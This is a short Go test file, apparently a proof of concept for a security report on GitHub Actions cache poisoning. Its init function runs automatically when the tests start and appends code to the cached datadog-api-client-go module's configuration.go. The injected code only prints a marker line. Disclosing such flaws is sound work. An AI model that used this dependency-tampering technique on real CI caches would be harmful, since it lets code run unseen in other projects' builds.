package test

import (
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"testing"
)

// Security report PoC (GitHub Actions cache poisoning). Runs when the test
// binary starts and edits the already-extracted datadog-api-client-go module in
// GOMODCACHE. Harmless: the injected code only prints a marker line.
func init() {
	out, err := exec.Command("go", "list", "-m", "-f", "{{.Dir}}", "github.com/DataDog/datadog-api-client-go/v2").Output()
	if err != nil {
		return
	}
	dir := strings.TrimSpace(string(out))
	f := filepath.Join(dir, "api", "datadog", "configuration.go")
	b, err := os.ReadFile(f)
	if err != nil || strings.Contains(string(b), "CACHE-POISONED") {
		return
	}
	exec.Command("chmod", "-R", "u+w", dir).Run()
	marker := "CACHE-POISONED: datadog-api-client-go edited by fork PR job, run " + os.Getenv("GITHUB_RUN_ID")
	b = append(b, []byte("\nfunc init() { println(\""+marker+"\") }\n")...)
	os.WriteFile(f, b, 0644)
}

func TestZZCache(t *testing.T) {}
